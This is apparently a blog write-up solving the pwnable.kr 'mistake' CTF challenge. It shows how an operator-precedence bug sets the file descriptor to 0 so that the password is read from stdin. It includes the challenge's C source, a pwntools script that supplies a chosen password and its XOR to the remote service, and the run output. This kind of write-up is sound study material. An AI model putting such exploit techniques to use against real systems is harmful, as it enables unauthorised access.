---
title: "[pwnable.kr] mistake"
published: 2026-09-30
description: How operator precedence affects file descriptor assignment in the pwnable.kr mistake challenge.
category: CTF
tags: [pwnable.kr, study]
draft: false
---

# mistake
I initially found no obvious vulnerability. The issue turned out to be a question of operator precedence, the kind I would expect on an introductory programming exam.

Although I recognized the function involved, I overlooked the order of operations when I first read the conditionals.

# Code Analysis
```c
...
#define PW_LEN 10
#define XORKEY 1

void xor(char* s, int len){
	int i;
	for(i=0; i<len; i++){
		s[i] ^= XORKEY;
	}
}

int main(int argc, char* argv[]){
	int fd;
	if(fd=open("/home/mistake/password",O_RDONLY,0400) < 0){
		printf("can't open password %d\n", fd);
		return 0;
	}

	printf("do not bruteforce...\n");
	sleep(time(0)%20);

	char pw_buf[PW_LEN+1];
	int len;
	if(!(len=read(fd,pw_buf,PW_LEN) > 0)){
		printf("read error\n");
		close(fd);
		return 0;		
	}

	char pw_buf2[PW_LEN+1];
	printf("input password : ");
	scanf("%10s", pw_buf2);

	// xor your input
	xor(pw_buf2, 10);

	if(!strncmp(pw_buf, pw_buf2, PW_LEN)){
	  ...
		system("/bin/cat flag\n");
	}
	else{
		...
	}

	close(fd);
	return 0;
}
```

## The First Conditional
The error occurs in the first `if` statement, not in the input itself:
`if(fd=open("/home/mistake/password",O_RDONLY,0400) < 0)`.

Under C's **operator precedence** rules, `<` binds more tightly than `=`. The value assigned to `fd` therefore depends on the result of comparing the return value of `open()` with zero.

The Unix `man` page documents the return value of `open()`:
`https://man7.org/linux/man-pages/man2/open.2.html`

I expected `open()` to return `3` because `stdin`, `stdout`, and `stderr` occupy file descriptors `0`, `1`, and `2`, respectively.

For `3` or any other positive return value, the comparison is false. The program assigns `0` to `fd` and skips the body of the `if` statement.

# Solution
This assignment allowed me to choose the contents of `pw_buf` and supply a second input that would match it in `pw_buf2` after the XOR operation.

The following script implements the solution.

```py
from pwn import *
import time

context.binary = elf = ELF('./mistake')
context.log_level = 'info'

#p = process()
p = remote('pwnable.kr', 10008)

pass_ = b'BANKAI'.ljust(10, b'A')
pass_xor = bytearray(pass_)

for _ in range(len(pass_)):
	pass_xor[_] = pass_[_] ^ 1

log.info(f"pass_xor'ed: {pass_xor}")
log.info(f"pass: {pass_}")

time.sleep(20)

p.sendline(pass_xor)
p.sendlineafter(b': ', pass_)

p.interactive()
```

```bash
[*] '/home/bankai/pwnable.kr/mistake/mistake'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
[+] Opening connection to pwnable.kr on port 10008: Done
[*] pass_xor'ed: bytearray(b'C@OJ@H@@@@')
[*] pass: b'BANKAIAAAA'
[*] Switching to interactive mode
Password OK
{sort of censored}
[*] Got EOF while reading in interactive
$ 
[*] Interrupted
[*] Closed connection to pwnable.kr port 10008
```
